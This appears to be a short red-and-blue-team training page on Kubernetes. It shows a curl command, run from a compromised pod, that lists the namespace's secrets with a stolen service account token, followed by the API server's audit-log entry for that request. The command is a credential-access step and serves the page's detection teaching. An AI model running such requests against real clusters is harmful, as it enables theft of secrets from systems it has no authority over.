---
title: "Kubernetes: Listing Secrets"
weight: 7
summary: "Ask the API server for the namespace's secrets with a stolen token, then see exactly how that request looks in the audit log."
format: "Red and blue walkthrough"
---

## Enumerate

```text
root@apache-79f59487cb-ppqhn:/home/kubectl# curl --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

```json
{
  "kind": "SecretList",
  "apiVersion": "v1",
  "metadata": {
    "resourceVersion": "16094"
  },
  "items": []
```

## Logs

```json
"userAgent": "curl/8.14.1",
"objectRef": {
  "resource": "secrets",
  "namespace": "default",
  "apiVersion": "v1"
},
"responseStatus": {
  "metadata": {},
  "code": 200
},
"requestReceivedTimestamp": "2026-11-28T00:07:50.757289Z",
"stageTimestamp": "2026-11-28T00:07:50.759129Z",
"annotations": {
  "authentication.k8s.io/stale-token": "subject: system:serviceaccount:default:webapp-sa, seconds after warning threshold: 78",
  "authorization.k8s.io/decision": "allow",
  "authorization.k8s.io/reason": "RBAC: allowed by RoleBinding \"webapp-is-namespace-admin/default\" of Role \"webapp-sa\" to ServiceAccount \"webapp-sa/default\""
}
```
